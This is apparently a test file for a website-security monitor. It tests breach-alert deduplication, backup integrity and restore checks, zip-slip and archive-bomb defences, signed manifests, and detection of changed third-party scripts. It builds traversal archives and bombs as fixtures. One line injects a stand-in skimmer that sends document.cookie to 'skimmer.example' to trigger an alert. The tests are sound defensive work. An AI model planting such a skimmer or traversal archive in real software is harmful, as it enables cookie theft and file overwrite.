    const r2 = await breach.runBreachWatch({ config: bcfg(), provider, previousEntries: prev });
    assert.deepEqual(r2.alerts, []);
    const r3 = await breach.runBreachWatch({ config: bcfg(), provider: breach.hibpProvider('k', { transport: fakeHibp({ ...HIBP_ANSWER, ventas: ['Canva', 'Adobe', 'Dropbox'] }) }), previousEntries: prev });
    assert.deepEqual(r3.alerts.map(a => a.evidence.breach), ['Dropbox']);
    const panelText = r1.alerts.map(a => { const e = explainAlert(a.type, a.severity); return `${a.title} ${e.plain} ${e.doing}`; }).join('\n');
    const blob = JSON.stringify([r1, r2, r3]) + panelText;
    for (const s of SECRET_STRINGS) assert.ok(!blob.includes(s), `must never contain "${s}"`);
  });
});

// ------------------------------------------------------------------------------------------------
// 6. Backups
// ------------------------------------------------------------------------------------------------

function tarHeader(name, size, type = '0') {
  const h = Buffer.alloc(512);
  h.write(name.slice(0, 100), 0, 'utf8');
  h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116);
  h.write(size.toString(8).padStart(11, '0') + '\0', 124);
  h.write('00000000000\0', 136);
  h.write('        ', 148);
  h.write(type, 156);
  h.write('ustar\0', 257); h.write('00', 263);
  let sum = 0; for (const b of h) sum += b;
  h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
  return h;
}
function makeTar(entries) {
  const parts = [];
  for (const e of entries) {
    const data = Buffer.from(e.data || '');
    parts.push(tarHeader(e.name, data.length, e.type || '0'), data, Buffer.alloc((512 - (data.length % 512)) % 512));
  }
  parts.push(Buffer.alloc(1024));
  return Buffer.concat(parts);
}
function makeZip(entries) {
  const locals = []; const central = []; let off = 0;
  for (const e of entries) {
    const data = Buffer.from(e.data || '');
    const comp = e.store ? data : zlib.deflateRawSync(data);
    const name = Buffer.from(e.name);
    const crc = e.crc !== undefined ? e.crc : backup.crc32(data);
    const usize = e.usize !== undefined ? e.usize : data.length;
    const lh = Buffer.alloc(30); lh.writeUInt32LE(0x04034b50, 0); lh.writeUInt16LE(20, 4); lh.writeUInt16LE(e.store ? 0 : 8, 8); lh.writeUInt32LE(crc, 14); lh.writeUInt32LE(comp.length, 18); lh.writeUInt32LE(usize, 22); lh.writeUInt16LE(name.length, 26);
    const ch = Buffer.alloc(46); ch.writeUInt32LE(0x02014b50, 0); ch.writeUInt16LE(20, 4); ch.writeUInt16LE(20, 6); ch.writeUInt16LE(e.store ? 0 : 8, 10); ch.writeUInt32LE(crc, 16); ch.writeUInt32LE(comp.length, 20); ch.writeUInt32LE(usize, 24); ch.writeUInt16LE(name.length, 28); ch.writeUInt32LE(off, 42);
    locals.push(lh, name, comp); central.push(ch, name);
    off += 30 + name.length + comp.length;
  }
  const cd = Buffer.concat(central);
  const eocd = Buffer.alloc(22); eocd.writeUInt32LE(0x06054b50, 0); eocd.writeUInt16LE(entries.length, 8); eocd.writeUInt16LE(entries.length, 10); eocd.writeUInt32LE(cd.length, 12); eocd.writeUInt32LE(off, 16);
  return Buffer.concat([...locals, cd, eocd]);
}
const sha = (b) => crypto.createHash('sha256').update(b).digest('hex');

function backupDir(files) {
  const dir = tmp('bk-');
  for (const [name, data] of Object.entries(files)) fs.writeFileSync(path.join(dir, name), data);
  return dir;
}
function writeManifest(dir, backups, { sign = false } = {}) {
  const m = { schema: backup.MANIFEST_SCHEMA, backups };
  const doc = sign ? { manifest: m, ...(() => { const s = signPayload(m, KEYS.privateKeyPem); return { signature_base64: s.signature_base64, key_id: s.key_id }; })() } : m;
  const f = path.join(dir, 'manifest.json');
  fs.writeFileSync(f, JSON.stringify(doc));
  return f;
}
const resultOf = (r, name) => r.observation.backups.find(b => b.name === name);

describe('6. backup verification', () => {
  it('healthy tar.gz / zip / sql / json backups PASS with checksum and expected files; temp dirs cleaned', () => {
    const tgz = zlib.gzipSync(makeTar([{ name: 'site/', type: '5' }, { name: 'site/index.html', data: '<h1>hola</h1>' }, { name: 'site/db.sql', data: 'select 1;' }]));
    const zip = makeZip([{ name: 'uploads/a.txt', data: 'a'.repeat(5000) }, { name: 'uploads/b.txt', data: 'b', store: true }]);
    const sql = '-- PostgreSQL database dump\n\nCREATE TABLE t();\n\n-- PostgreSQL database dump complete\n\n';
    const dir = backupDir({ 'site.tar.gz': tgz, 'up.zip': zip, 'db.sql': sql, 'cfg.json': '{"clients":[],"version":2}' });
    const tmpRoot = tmp('restore-root-');
    const f = writeManifest(dir, [
      { name: 'site', path: 'site.tar.gz', kind: 'tar.gz', max_age_hours: 26, sha256: sha(tgz), expected_files: ['site/index.html', 'site/db.sql'] },
      { name: 'uploads', path: 'up.zip', kind: 'zip', max_age_hours: 26, sha256: sha(zip), expected_files: ['uploads/a.txt'] },
      { name: 'db', path: 'db.sql', kind: 'sql', max_age_hours: 26 },
      { name: 'cfg', path: 'cfg.json', kind: 'json', max_age_hours: 26, expected_keys: ['clients', 'version'] }
    ]);
    const r = backup.runBackupCheck({ manifestPath: f, tmpRoot });
    assert.deepEqual(r.alerts, []);
    assert.equal(resultOf(r, 'site').status, 'PASS');
    assert.equal(resultOf(r, 'uploads').status, 'PASS');
    assert.equal(resultOf(r, 'uploads').checks.restore.bytes, 5001);
    assert.equal(resultOf(r, 'db').status, 'PARTIAL', 'no sha256 in the manifest => checksum UNEXECUTED');
    assert.equal(resultOf(r, 'db').checks.checksum.status, 'UNEXECUTED');
    assert.equal(resultOf(r, 'db').checks.restore.status, 'PASS');
    assert.equal(resultOf(r, 'cfg').checks.restore.status, 'PASS');
    assert.deepEqual(fs.readdirSync(tmpRoot), [], 'restore directories are removed');
  });

  it('missing => CRITICAL, stale => HIGH, checksum mismatch => CRITICAL corrupt, missing expected file => restore-failed', () => {
    const tar = makeTar([{ name: 'a.txt', data: 'x' }]);
    const dir = backupDir({ 'old.tar': tar, 'bad.tar': tar, 'partial.tar': tar });
    const old = new Date(Date.now() - 3 * DAY); fs.utimesSync(path.join(dir, 'old.tar'), old, old);
    const f = writeManifest(dir, [
      { name: 'gone', path: 'nope.tar', kind: 'tar', max_age_hours: 24 },
      { name: 'old', path: 'old.tar', kind: 'tar', max_age_hours: 24, sha256: sha(tar) },
      { name: 'bad', path: 'bad.tar', kind: 'tar', max_age_hours: 24, sha256: '0'.repeat(64) },
      { name: 'partial', path: 'partial.tar', kind: 'tar', max_age_hours: 24, expected_files: ['a.txt', 'b.txt'] }
    ]);
    const r = backup.runBackupCheck({ manifestPath: f });
    assert.deepEqual(types(r.alerts).sort(), ['backup-corrupt:CRITICAL', 'backup-missing:CRITICAL', 'backup-restore-failed:CRITICAL', 'backup-stale:HIGH']);
    assert.equal(resultOf(r, 'gone').status, 'FAIL');
    assert.equal(resultOf(r, 'old').checks.restore.status, 'PASS', 'stale but restorable');
    assert.equal(resultOf(r, 'bad').checks.restore.status, 'UNEXECUTED');
    assert.deepEqual(resultOf(r, 'partial').checks.restore.missing, ['b.txt']);
    assert.equal(monitor.exitCodeFor(r.alerts), 1);
  });

  it('zip-slip and absolute paths are rejected before anything is written (tar and zip)', () => {
    const victim = path.join(WORK, 'victim.txt');
    const cases = {
      'slip.tar': makeTar([{ name: 'ok.txt', data: 'fine' }, { name: '../../victim.txt', data: 'pwned' }]),
      'abs.tar': makeTar([{ name: victim, data: 'pwned' }]),
      'slip.zip': makeZip([{ name: '../victim.txt', data: 'pwned' }]),
      'win.zip': makeZip([{ name: '..\\..\\victim.txt', data: 'pwned' }])
    };
    const dir = backupDir(cases);
    const tmpRoot = tmp('slip-root-');
    const f = writeManifest(dir, Object.keys(cases).map((n, i) => ({ name: `b${i}`, path: n, kind: n.endsWith('.zip') ? 'zip' : 'tar', max_age_hours: 24 })));
    const r = backup.runBackupCheck({ manifestPath: f, tmpRoot });
    for (const b of r.observation.backups) { assert.equal(b.status, 'FAIL', b.name); assert.match(b.checks.restore.reason, /traversal|absolute|escapes/); }
    assert.ok(r.alerts.every(a => a.type === 'backup-restore-failed' && a.severity === 'CRITICAL'));
    assert.ok(!fs.existsSync(victim), 'nothing was written outside the restore directory');
    assert.deepEqual(fs.readdirSync(tmpRoot), []);
    assert.throws(() => backup.safeJoin('/tmp/x', '../y'), /traversal/);
    assert.throws(() => backup.safeJoin('/tmp/x', 'C:/y'), /absolute/);
  });

  it('archive bombs: gzip output cap, declared zip size cap, entry-count cap; corrupt CRC / header => corrupt', () => {
    const bomb = zlib.gzipSync(makeTar([{ name: 'zeros.bin', data: Buffer.alloc(3 * 1024 * 1024) }]));
    const many = makeTar(Array.from({ length: 30 }, (_, i) => ({ name: `f${i}.txt`, data: 'x' })));
    const bigZip = makeZip([{ name: 'z.bin', data: Buffer.alloc(2 * 1024 * 1024) }]);
    const liar = makeZip([{ name: 'l.bin', data: Buffer.alloc(4096), usize: 10 }]);
    const badCrc = makeZip([{ name: 'c.txt', data: 'hello', crc: 1234 }]);
    const badTar = makeTar([{ name: 'a.txt', data: 'x' }]); badTar[0] = 0x41;
    const dir = backupDir({ 'bomb.tar.gz': bomb, 'many.tar': many, 'big.zip': bigZip, 'liar.zip': liar, 'crc.zip': badCrc, 'hdr.tar': badTar });
    assert.ok(bomb.length < 20000, 'small on disk');
    const f = writeManifest(dir, [
      { name: 'bomb', path: 'bomb.tar.gz', kind: 'tar.gz', max_age_hours: 24, max_extract_bytes: 1024 * 1024 },
      { name: 'many', path: 'many.tar', kind: 'tar', max_age_hours: 24, max_entries: 10 },
      { name: 'big', path: 'big.zip', kind: 'zip', max_age_hours: 24, max_extract_bytes: 1024 * 1024 },
      { name: 'liar', path: 'liar.zip', kind: 'zip', max_age_hours: 24 },
      { name: 'crc', path: 'crc.zip', kind: 'zip', max_age_hours: 24 },
      { name: 'hdr', path: 'hdr.tar', kind: 'tar', max_age_hours: 24 }
    ]);
    const r = backup.runBackupCheck({ manifestPath: f });
    const reason = (n) => resultOf(r, n).checks.restore.reason;
    assert.match(reason('bomb'), /archive bomb guard/);
    assert.match(reason('many'), /more than 10 entries/);
    assert.match(reason('big'), /declared uncompressed size/);
    assert.match(reason('liar'), /inflates past its declared size/);
    assert.match(reason('crc'), /CRC-32 mismatch/);
    assert.match(reason('hdr'), /checksum mismatch/);
    const t = Object.fromEntries(r.alerts.map(a => [a.evidence.backup, a.type]));
    assert.deepEqual(t, { bomb: 'backup-restore-failed', many: 'backup-restore-failed', big: 'backup-restore-failed', liar: 'backup-restore-failed', crc: 'backup-corrupt', hdr: 'backup-corrupt' });
  });

  it('sqlite header-only => PARTIAL; pg_dump custom => PARTIAL; truncated SQL dump => restore-failed', () => {
    const sqlite = Buffer.alloc(4096 * 2); sqlite.write('SQLite format 3\0', 0, 'latin1'); sqlite.writeUInt16BE(4096, 16);
    const dir = backupDir({ 'a.db': sqlite, 'b.db': Buffer.from('not sqlite at all, just text padding padding padding padding padding padding padding padding padding padding'), 'c.dump': Buffer.concat([Buffer.from('PGDMP'), Buffer.alloc(100)]), 'd.sql.gz': zlib.gzipSync('-- MySQL dump 10.13\nINSERT INTO t VALUES (1);\n'), 'e.sql': '' });
    const f = writeManifest(dir, [
      { name: 'a', path: 'a.db', kind: 'sqlite', max_age_hours: 24 },
      { name: 'b', path: 'b.db', kind: 'sqlite', max_age_hours: 24 },
      { name: 'c', path: 'c.dump', kind: 'pg_dump-custom', max_age_hours: 24 },
      { name: 'd', path: 'd.sql.gz', kind: 'sql.gz', max_age_hours: 24 },
      { name: 'e', path: 'e.sql', kind: 'sql', max_age_hours: 24 }
    ]);
    const r = backup.runBackupCheck({ manifestPath: f });
    assert.equal(resultOf(r, 'a').checks.restore.status, 'PARTIAL');
    assert.match(resultOf(r, 'a').checks.restore.reason, /no SQLite reader/);
    assert.equal(resultOf(r, 'b').checks.restore.status, 'FAIL');
    assert.equal(resultOf(r, 'c').checks.restore.status, 'PARTIAL');
    assert.match(resultOf(r, 'd').checks.restore.reason, /no completion footer/);
    const t = Object.fromEntries(r.alerts.map(a => [a.evidence.backup, a.type]));
    assert.deepEqual(t, { b: 'backup-corrupt', d: 'backup-restore-failed', e: 'backup-restore-failed' });
  });

  it('signed manifest: verified with the operator key; tampering, unsigned-with-key and bad entries are refused', () => {
    const dir = backupDir({ 'x.json': '{}' });
    const entries = [{ name: 'x', path: 'x.json', kind: 'json', max_age_hours: 24, sha256: sha('{}') }];
    const f = writeManifest(dir, entries, { sign: true });
    const r = backup.runBackupCheck({ manifestPath: f, publicKeyPem: KEYS.publicKeyPem });
    assert.equal(r.observation.manifest_signed, true);
    assert.equal(resultOf(r, 'x').status, 'PASS');
    const doc = JSON.parse(fs.readFileSync(f, 'utf8')); doc.manifest.backups[0].sha256 = '1'.repeat(64); fs.writeFileSync(f, JSON.stringify(doc));
    assert.throws(() => backup.runBackupCheck({ manifestPath: f, publicKeyPem: KEYS.publicKeyPem }), /signature invalid/);
    const u = writeManifest(dir, entries);
    assert.throws(() => backup.runBackupCheck({ manifestPath: u, publicKeyPem: KEYS.publicKeyPem }), /not signed/);
    assert.equal(backup.runBackupCheck({ manifestPath: u }).observation.manifest_signed, false);
    assert.throws(() => backup.runBackupCheck({ manifestPath: writeManifest(dir, [{ name: 'x', path: 'x.json', kind: 'rar', max_age_hours: 1 }]) }), /kind must be one of/);
    assert.throws(() => backup.runBackupCheck({ manifestPath: writeManifest(dir, [{ name: 'x', path: 'x.json', kind: 'json', max_age_hours: 1, bucket: 's3://x' }]) }), /unknown key/);
  });

  it('CLI: monitor backups signs the result into history, exit code follows the alerts, strict flags', async () => {
    const dir = backupDir({ 'ok.json': '{"a":1}' });
    const f = writeManifest(dir, [{ name: 'ok', path: 'ok.json', kind: 'json', max_age_hours: 24, sha256: sha('{"a":1}') }, { name: 'gone', path: 'missing.tar.gz', kind: 'tar.gz', max_age_hours: 24 }]);
    const kd = tmp('keys-'); const keyFile = path.join(kd, 'k.pem'); const pubFile = path.join(kd, 'p.pem');
    fs.writeFileSync(keyFile, KEYS.privateKeyPem, { mode: 0o600 }); fs.writeFileSync(pubFile, KEYS.publicKeyPem);
    const state = tmp('state-'); const alertsOut = path.join(tmp('out-'), 'a.json');
    const r = await quiet(() => runCli(['monitor', 'backups', '--manifest', f, '--state-dir', state, '--key', keyFile, '--alerts-out', alertsOut]));
    assert.equal(r.code, 1, r.out);
    assert.match(r.out, /PASS\s+ok/); assert.match(r.out, /FAIL\s+gone/);
    const a = JSON.parse(fs.readFileSync(alertsOut, 'utf8'));
    assert.deepEqual(a.alerts.map(x => `${x.type}:${x.status}`), ['backup-missing:new']);
    const r2 = await quiet(() => runCli(['monitor', 'backups', '--manifest', f, '--state-dir', state, '--key', keyFile, '--alerts-out', alertsOut]));
    assert.equal(r2.code, 1);
    assert.equal(JSON.parse(fs.readFileSync(alertsOut, 'utf8')).alerts[0].status, 'ongoing');
    const v = history.verifyHistory(state, KEYS.publicKeyPem, { stream: 'backups' });
    assert.ok(v.valid, v.errors.join('; ')); assert.equal(v.streams[0].entries, 2);
    assert.equal((await quiet(() => runCli(['monitor', 'backups', '--manifest', f, '--state-dir', state]))).code, 3, '--state-dir needs --key');
    assert.equal((await quiet(() => runCli(['monitor', 'backups']))).code, 3, '--manifest is required');
    const okOnly = writeManifest(dir, [{ name: 'ok', path: 'ok.json', kind: 'json', max_age_hours: 24, sha256: sha('{"a":1}') }]);
    assert.equal((await quiet(() => runCli(['monitor', 'backups', '--manifest', okOnly]))).code, 0);
    assert.equal((await quiet(() => runCli(['monitor', 'backups', '--manifest', okOnly, '--manifest-pubkey', pubFile]))).code, 1, 'pubkey given but manifest unsigned => security failure');
  });
});

// ------------------------------------------------------------------------------------------------
// Integration: third-party script hashing within the request budget + lookalike/breach wiring
// ------------------------------------------------------------------------------------------------

function makePki() {
  const dir = tmp('pki-');
  const o = (...a) => execFileSync('openssl', a, { cwd: dir, stdio: 'ignore' });
  o('req', '-x509', '-newkey', 'ec', '-pkeyopt', 'ec_paramgen_curve:P-256', '-nodes', '-keyout', 'ca.key', '-out', 'ca.pem', '-days', '3650', '-subj', '/CN=Castle Guard Test CA', '-addext', 'basicConstraints=critical,CA:TRUE', '-addext', 'keyUsage=critical,keyCertSign,cRLSign');
  fs.writeFileSync(path.join(dir, 'ext.cnf'), 'subjectAltName=DNS:localhost,IP:127.0.0.1\nbasicConstraints=CA:FALSE\nkeyUsage=critical,digitalSignature\nextendedKeyUsage=serverAuth\n');
  o('req', '-newkey', 'ec', '-pkeyopt', 'ec_paramgen_curve:P-256', '-nodes', '-keyout', 'leaf.key', '-out', 'leaf.csr', '-subj', '/CN=localhost');
  o('x509', '-req', '-in', 'leaf.csr', '-CA', 'ca.pem', '-CAkey', 'ca.key', '-CAcreateserial', '-out', 'leaf.pem', '-days', '365', '-extfile', 'ext.cnf');
  return { caPath: path.join(dir, 'ca.pem'), cert: fs.readFileSync(path.join(dir, 'leaf.pem')), key: fs.readFileSync(path.join(dir, 'leaf.key')) };
}

describe('integration: observer + runSiteMonitor wiring (local HTTPS only)', { skip: NO_OPENSSL }, () => {
  it('third-party scripts are hashed (cap 10, own allowance), a swapped vendor build alerts; lookalike and breach results are signed into the run', async () => {
    const pki = makePki();
    const state = { vendor: 'window.v = 1;\n' };
    let port;
    const server = https.createServer({ cert: pki.cert, key: pki.key }, (req, res) => {
      const u = new URL(req.url, 'https://localhost');
      res.setHeader('strict-transport-security', 'max-age=63072000');
      if (u.pathname === '/') {
        const scripts = Array.from({ length: 12 }, (_, i) => `<script src="https://127.0.0.1:${port}/vendor${i}.js"></script>`).join('');
        res.setHeader('content-type', 'text/html; charset=utf-8');
        return res.end(`<!doctype html><html><head><title>Tienda</title>${scripts}</head><body><h1>Tienda</h1><p>${'Contenido de la tienda. '.repeat(20)}</p></body></html>`);
      }
      const m = /^\/vendor(\d+)\.js$/.exec(u.pathname);
      if (m) { res.setHeader('content-type', 'text/javascript'); return res.end(m[1] === '0' ? state.vendor : `window.v${m[1]} = 1;\n`); }
      res.statusCode = 404; res.end('nf');
    });
    servers.push(server);
    port = await new Promise((r) => server.listen(0, '127.0.0.1', () => r(server.address().port)));
    const siteUrl = `https://localhost:${port}/`;
    const ca = live.internals.readLiveCa(pki.caPath);
    const resolver = fakeResolver({ localhost: { A: ['127.0.0.1'] } });
    const config = { max_pages: 1, max_resources: 0, hash_third_party_scripts: true, check_lookalikes: true, lookalike_domain: 'tienda-castle.com.mx', lookalike_max_lookups: 12, check_breaches: true, authorized_breach_domains: ['tienda-castle.com.mx'] };
    const { doc } = await monitor.createBaseline({ siteUrl, config, ca, resolver, skip: new Set(['http']), maxRequests: 60, privateKeyPem: KEYS.privateKeyPem });
    const tp = doc.baseline.observation.third_party_scripts;
    assert.equal(tp.total, 12); assert.equal(tp.hashed, TP_SCRIPT_MAX); assert.equal(tp.status, 'PARTIAL', 'over the cap => PARTIAL, never silent');
    assert.ok(tp.scripts.filter(s => !s.fetched).every(s => /cap \(10\) reached/.test(s.error)));
    assert.ok(tp.scripts.filter(s => s.fetched).every(s => s.sha256 && s.sha384));
    const bfile = path.join(tmp('b-'), 'baseline.json'); fs.writeFileSync(bfile, JSON.stringify(doc));
    const stateDir = tmp('st-');
    const lzones = { 'tienda-castle.com': { NS: ['ns'], MX: [{ priority: 1, exchange: 'mx.x.' }] } };
    const runOpts = { siteUrl, baselinePath: bfile, stateDir, privateKeyPem: KEYS.privateKeyPem, ca, skip: new Set(['http']), maxRequests: 60, breachProvider: breach.fixtureBreachProvider({ 'tienda-castle.com.mx': { 'maria.lopez': ['Adobe'] } }) };
    const r1 = await monitor.runSiteMonitor({ ...runOpts, resolver: Object.assign(fakeResolver({ ...lzones, localhost: { A: ['127.0.0.1'] } })) });
    assert.ok(!r1.alerts.some(a => a.type === 'third-party-script-changed'));
    assert.equal(r1.observation.lookalikes.schema, look.LOOKALIKE_SCHEMA);
    assert.ok(r1.observation.lookalikes.lookups_used <= 12);
    assert.ok(r1.alerts.some(a => a.type === 'lookalike-domain' && a.severity === 'HIGH'), types(r1.alerts).join());
    assert.ok(r1.alerts.some(a => a.type === 'breach-exposure-new'));
    assert.match(r1.observation.site.coverage.third_party_scripts, /^PARTIAL \(10\/12 hashed\)/);
    assert.ok(r1.observation.site.coverage.lookalikes && r1.observation.site.coverage.breaches);
    assert.ok(!JSON.stringify(r1).includes('maria.lopez'), 'no alias in the signed entry');
    state.vendor = 'window.v = 1; fetch("https://skimmer.example/c?d="+document.cookie);\n';
    const r2 = await monitor.runSiteMonitor({ ...runOpts, resolver: fakeResolver({ ...lzones, localhost: { A: ['127.0.0.1'] } }) });
    const ch = r2.alerts.filter(a => a.type === 'third-party-script-changed');
    assert.equal(ch.length, 1); assert.equal(ch[0].severity, 'HIGH'); assert.match(ch[0].title, /vendor0\.js/);
    assert.ok(!r2.alerts.some(a => a.type === 'resource-content-changed' && /vendor0/.test(a.title)));
    assert.ok(!r2.alerts.some(a => a.type === 'lookalike-domain'), 'known look-alike does not alert twice');
    assert.ok(!r2.alerts.some(a => a.type === 'breach-exposure-new'), 'known breach does not alert twice');
    assert.ok(r2.observation.site.limits.requests_used <= 60);
    assert.ok(history.verifyHistory(stateDir, KEYS.publicKeyPem).valid);
  });
});
